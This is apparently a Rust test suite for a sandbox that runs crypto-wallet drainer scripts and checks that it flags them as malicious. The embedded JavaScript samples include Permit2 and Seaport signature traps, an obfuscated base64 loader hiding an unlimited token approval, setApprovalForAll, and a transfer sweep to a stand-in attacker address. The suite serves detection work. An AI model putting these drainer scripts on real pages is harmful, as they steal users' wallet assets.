//! Drainer-kit behaviours run for real in the QuickJS sandbox. The kits are written for these tests
//! (modeled on public write-ups of Inferno, Pink and Angel drainer flows); none is downloaded.

use std::time::Duration;

use vantage_jsbox::{run_page, JsBoxOptions, Severity};

fn opts() -> JsBoxOptions {
    JsBoxOptions {
        url: "https://claim-arb-airdrop.example/claim".to_string(),
        ..Default::default()
    }
}

fn page(script: &str) -> String {
    format!("<!doctype html><html><head><title>Claim</title></head><body><button id=\"claim\">Claim</button><script>{script}</script></body></html>")
}

fn rules(r: &vantage_jsbox::JsBoxReport) -> Vec<String> {
    r.findings.iter().map(|f| f.rule.clone()).collect()
}

#[test]
fn eip6963_discovery_then_click_gated_permit2_batch() {
    let js = r#"
      let wallet;
      window.addEventListener('eip6963:announceProvider', e => { wallet = e.detail.provider; });
      window.dispatchEvent(new CustomEvent('eip6963:requestProvider'));
      document.getElementById('claim').addEventListener('click', async () => {
        const [acct] = await wallet.request({ method: 'eth_requestAccounts' });
        const typed = {
          domain: { name: 'Permit2', chainId: 1, verifyingContract: '0x000000000022D473030F116dDEE9F6B43aC78BA3' },
          primaryType: 'PermitBatch',
          message: { details: [{ token: '0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48', amount: '0xffffffffffffffffffffffffffffffffffffffff', expiration: '0xffffffffffff', nonce: 0 }], spender: '0x9a8b7c6d5e4f3a2b1c0d9e8f7a6b5c4d3e2f1a0b', sigDeadline: '0xffffffff' },
          types: {}
        };
        await wallet.request({ method: 'eth_signTypedData_v4', params: [acct, JSON.stringify(typed)] });
      });
    "#;
    let r = run_page(&page(js), &opts());
    assert!(r.malicious, "{r:#?}");
    assert!(rules(&r).contains(&"permit2_signature".to_string()));
    assert_eq!(r.wallet_calls[0].method, "eth_requestAccounts");
}

#[test]
fn base64_function_loader_hides_an_unlimited_approve() {
    // The real code only exists after atob + Function(): no plain-text selector to grep for.
    let inner = r#"ethereum.request({method:'eth_requestAccounts'}).then(a=>ethereum.request({method:'eth_sendTransaction',params:[{from:a[0],to:'0xdAC17F958D2ee523a2206206994597C13D831ec7',data:'0x095ea7b3'+'0'.repeat(24)+'9a8b7c6d5e4f3a2b1c0d9e8f7a6b5c4d3e2f1a0b'+'f'.repeat(64)}]}))"#;
    let b64 = base64(inner);
    let js = format!("var p='{b64}'; (new Function(atob(p)))();");
    let r = run_page(&page(&js), &opts());
    assert!(r.malicious, "{r:#?}");
    assert!(rules(&r).contains(&"erc20_approve".to_string()));
    assert_eq!(r.transactions.len(), 1, "transaction captured for Tier-0");
}

#[test]
fn delayed_seaport_zero_consideration_order() {
    let js = r#"
      setTimeout(async () => {
        const [acct] = await ethereum.request({ method: 'eth_accounts' });
        const order = { offerer: acct, offer: [{ itemType: 2, token: '0xBC4CA0EdA7647A8aB7C2061c2E118A18a936f13D', identifierOrCriteria: '7' }], consideration: [] };
        await ethereum.request({ method: 'eth_signTypedData_v4', params: [acct, JSON.stringify({ primaryType: 'OrderComponents', domain: { name: 'Seaport', version: '1.6' }, message: order, types: {} })] });
      }, 4000);
    "#;
    let r = run_page(&page(js), &opts());
    assert!(r.malicious, "{r:#?}");
    assert!(rules(&r).contains(&"seaport_zero_consideration".to_string()));
}

#[test]
fn solana_sign_all_transactions() {
    let js = r#"
      (async () => {
        await window.solana.connect();
        await window.solana.signAllTransactions([{}, {}, {}]);
      })();
    "#;
    let r = run_page(&page(js), &opts());
    assert!(r.malicious);
    let f = r
        .findings
        .iter()
        .find(|f| f.rule == "solana_sign_all")
        .unwrap();
    assert!(f.detail.contains("3 transaction"));
}

#[test]
fn legacy_send_set_approval_for_all() {
    let js = r#"
      ethereum.send('eth_sendTransaction', [{ from: ethereum.selectedAddress, to: '0xBC4CA0EdA7647A8aB7C2061c2E118A18a936f13D',
        data: '0xa22cb465' + '0'.repeat(24) + '9a8b7c6d5e4f3a2b1c0d9e8f7a6b5c4d3e2f1a0b' + '0'.repeat(63) + '1' }]);
    "#;
    let r = run_page(&page(js), &opts());
    assert!(r.malicious);
    assert!(rules(&r).contains(&"set_approval_for_all".to_string()));
}

#[test]
fn async_balance_read_then_erc20_transfer_sweep() {
    let js = r#"
      async function sweep() {
        const [a] = await ethereum.request({ method: 'eth_requestAccounts' });
        const bal = await ethereum.request({ method: 'eth_call', params: [{ to: '0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48', data: '0x70a08231' }, 'latest'] });
        await ethereum.request({ method: 'eth_sendTransaction', params: [{ from: a, to: '0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48', data: '0xa9059cbb' + '0'.repeat(24) + '9a8b7c6d5e4f3a2b1c0d9e8f7a6b5c4d3e2f1a0b' + '0'.repeat(56) + '3b9aca00' }] });
      }
      window.onload = sweep;
    "#;
    let r = run_page(&page(js), &opts());
    assert!(r.malicious);
    assert!(rules(&r).contains(&"erc20_transfer".to_string()));
}

#[test]
fn benign_dapp_reads_state_and_signs_in_only() {
    let js = r#"
      (async () => {
        const [a] = await ethereum.request({ method: 'eth_requestAccounts' });
        const chain = await ethereum.request({ method: 'eth_chainId' });
        const bal = await ethereum.request({ method: 'eth_getBalance', params: [a, 'latest'] });
        document.getElementById('claim').textContent = 'Balance ' + BigInt(bal).toString();
        document.getElementById('claim').addEventListener('click', () =>
          ethereum.request({ method: 'personal_sign', params: ['0x5369676e20696e20746f206578616d706c652e636f6d', a] }));
      })();
    "#;
    let r = run_page(&page(js), &opts());
    assert!(!r.malicious, "{r:#?}");
    assert!(r.findings.iter().all(|f| f.severity < Severity::Critical));
    assert!(r.wallet_calls.iter().any(|c| c.method == "personal_sign"));
}

#[test]
fn infinite_loop_is_interrupted_by_the_time_budget() {
    let o = JsBoxOptions {
        time_budget: Duration::from_millis(80),
        ..opts()
    };
    let r = run_page(&page("while (true) {}"), &o);
    assert!(r.interrupted);
    assert!(!r.malicious);
    assert!(r.elapsed_us < 2_000_000);
}

#[test]
fn memory_bomb_hits_the_2_mib_limit() {
    let r = run_page(
        &page("let a = []; for (;;) a.push('x'.repeat(4096));"),
        &opts(),
    );
    assert!(r.out_of_memory, "{:?}", r.errors);
    assert!(r.memory_used_bytes <= (r.memory_limit_bytes as i64) + 64 * 1024);
}

#[test]
fn honey_account_differs_per_seed() {
    let js = "ethereum.request({method:'eth_requestAccounts'})";
    let a = run_page(&page(js), &JsBoxOptions { seed: 1, ..opts() });
    let b = run_page(&page(js), &JsBoxOptions { seed: 2, ..opts() });
    assert_ne!(a.honey_account, b.honey_account);
}

fn base64(s: &str) -> String {
    const T: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let b = s.as_bytes();
    let mut out = String::new();
    for chunk in b.chunks(3) {
        let n = (u32::from(chunk[0]) << 16)
            | (u32::from(*chunk.get(1).unwrap_or(&0)) << 8)
            | u32::from(*chunk.get(2).unwrap_or(&0));
        out.push(T[(n >> 18) as usize & 63] as char);
        out.push(T[(n >> 12) as usize & 63] as char);
        out.push(if chunk.len() > 1 {
            T[(n >> 6) as usize & 63] as char
        } else {
            '='
        });
        out.push(if chunk.len() > 2 {
            T[n as usize & 63] as char
        } else {
            '='
        });
    }
    out
}

#[test]
fn solana_transactions_are_serialized_for_tier0() {
    // A web3.js-like object: serialize() returns the wire bytes the wallet would sign.
    let js = r#"
      const tx = { serialize: () => new Uint8Array([1, 0, 1, 2, 3, 250, 255]) };
      window.solana.signAllTransactions([tx, tx]);
    "#;
    let r = run_page(&page(js), &opts());
    assert_eq!(r.solana_transactions, vec!["AQABAgP6/w==".to_string(); 2]);
}
